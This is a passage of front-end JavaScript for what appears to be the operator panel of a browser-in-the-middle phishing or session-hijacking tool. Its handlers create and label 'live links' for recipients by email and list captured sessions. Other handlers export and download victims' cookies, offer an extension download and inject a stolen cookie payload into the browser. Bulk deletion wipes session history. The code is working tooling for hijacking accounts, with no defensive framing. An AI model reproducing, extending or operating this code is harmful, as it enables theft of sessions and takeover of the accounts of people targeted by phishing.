      var r = await API.post('/api/v1/bitm-links/clear', {});
      toast('Deleted ' + (r.deleted || 0) + ' live link(s)', 'ok');
      render();
    });
  },
  'bitm-rename': function (id) {
    var cur = (S.links || []).filter(function (l) { return l.token === id; })[0];
    var label = prompt('Label for this live link (for example the recipient email or note):', cur ? (cur.label || '') : '');
    if (label === null) return;
    run(async function () {
      await API.post('/api/v1/bitm-links/' + encodeURIComponent(id) + '/label', { label: label });
      toast('Label saved', 'ok');
      render();
    });
  },
  export: function (id) { window.open(scopeURL('/api/v1/sessions/export?format=' + id)); },
  sess: function (id) { run(function () { return openSession(id); }); },
  'sess-del': function (id) { if (confirm('Delete session #' + id + '?')) run(async function () { await API.del('/api/v1/sessions/' + id); toast('Deleted', 'ok'); closeDrawer(); render(); }); },
  'sess-export': function (id) { window.open(scopeURL('/api/v1/sessions/' + id + '/cookies')); },
  'transfer-local': function (id) { run(function () { return transferLocal(id); }); },
  'transfer-link-local': function (id) { run(function () { return transferLinkLocal(id); }); },
  'ext-download': function () { window.open(scopeURL('/api/v1/extension.zip')); },
  inject: function (id) { run(function () { return inject(id); }); },
  'inject-current': function () { openInjectModes(); },
  'dl-payload': function () { if (S.injectPayload) downloadCookieFile(S.injectPayload); },
  inj: function (mode, el) {
    if (el && el.getAttribute('data-mode')) mode = el.getAttribute('data-mode');
    if (!S.injectPayload || !mode) return;
    window.postMessage({ type: 'DO_INJECT', payload: S.injectPayload, mode: mode }, '*');
  },
  'dl-cookies': function (id) { run(async function () { downloadCookieFile(await API.get('/api/v1/sessions/' + id + '/cookies')); }); },
  'open-target': function (id, el) { window.open(el.getAttribute('data-copy'), '_blank'); },
  sel: function (id, el) { S.selected[id] = el.checked; updSel(); },
  selall: function (id, el) {
    S.sessions.forEach(function (s) { if (el.checked) S.selected[s.id] = true; else delete S.selected[s.id]; });
    $$('[data-act=sel]').forEach(function (c) { c.checked = el.checked; });
    updSel();
  },
  'bulk-del': function () {
    var ids = Object.keys(S.selected).filter(function (k) { return S.selected[k]; });
    if (!ids.length) return;
    if (!confirm('Delete ' + ids.length + ' session(s)?')) return;
    run(async function () { await API.post('/api/v1/sessions/delete', { ids: ids.map(Number) }); S.selected = {}; toast('Deleted', 'ok'); render(); });
  },
  'sessions-clear': function () {
    if (!confirm('Delete ALL session history? This cannot be undone.')) return;
    run(async function () {
      var r = await API.post('/api/v1/sessions/clear', {});
      S.selected = {};
      S.pageNum = 0;
      toast('Cleared ' + (r.deleted || 0) + ' session(s)', 'ok');
      render();
    });
  }
};
function updSel() {
  var n = Object.keys(S.selected).filter(function (k) { return S.selected[k]; }).length;
  var c = $('#selCount'); if (c) c.textContent = n + ' selected';
  var b = $('#bulkBtn'); if (b) b.style.display = n ? '' : 'none';
}

document.addEventListener('click', function (e) {
  var t = e.target;
  while (t && t !== document && !(t.getAttribute && t.getAttribute('data-act'))) t = t.parentNode;
  if (!t || t === document) return;
  var act = t.getAttribute('data-act');
  if (act === 'sel' || act === 'selall') return; // handled by change
  var fn = ACTIONS[act];
  if (!fn) return;
  e.preventDefault();
  fn(t.getAttribute('data-id'), t);
});
document.addEventListener('keydown', function (e) {
  if (e.key === 'Escape') { closeModal(); closeDrawer(); closeSide(); }
});
document.addEventListener('change', function (e) {
  var el = e.target;
  if (el && el.getAttribute && (el.getAttribute('data-act') === 'sel' || el.getAttribute('data-act') === 'selall')) {
    ACTIONS[el.getAttribute('data-act')](el.getAttribute('data-id'), el);
  }
});
$('#scrim').addEventListener('click', function () { closeDrawer(); closeModal(); closeSide(); });
var mb = $('#menuBtn'); if (mb) mb.addEventListener('click', function () { var s = document.getElementById('side'); if (!s) return; var open = s.classList.toggle('open'); $('#scrim').classList.toggle('open', open); });

var debT = null;
function debounce(fn, ms) { clearTimeout(debT); debT = setTimeout(fn, ms); }

function startTimer() {
  clearInterval(S.timer);
  S.timer = setInterval(function () {
    if (document.hidden) return;
    var ae = document.activeElement;
    if (ae && (ae.tagName === 'INPUT' || ae.tagName === 'SELECT' || ae.tagName === 'TEXTAREA') && $('#content').contains(ae)) return;
    render();
  }, 4000);
}
document.addEventListener('visibilitychange', function () { if (!document.hidden) render(); });
window.addEventListener('focus', function () { render(); });

/* init */
(async function init() {
  try {
    var saved = localStorage.getItem('theme'); if (saved) document.documentElement.setAttribute('data-theme', saved);
    S.stats = await API.get('/api/v1/overview');
    await render();
    startTimer();
  } catch (e) {
    if ((e.message || '').indexOf('unauthorized') < 0) $('#content').innerHTML = '<div class="empty">' + esc(e.message) + '</div>';
  }
})();
`
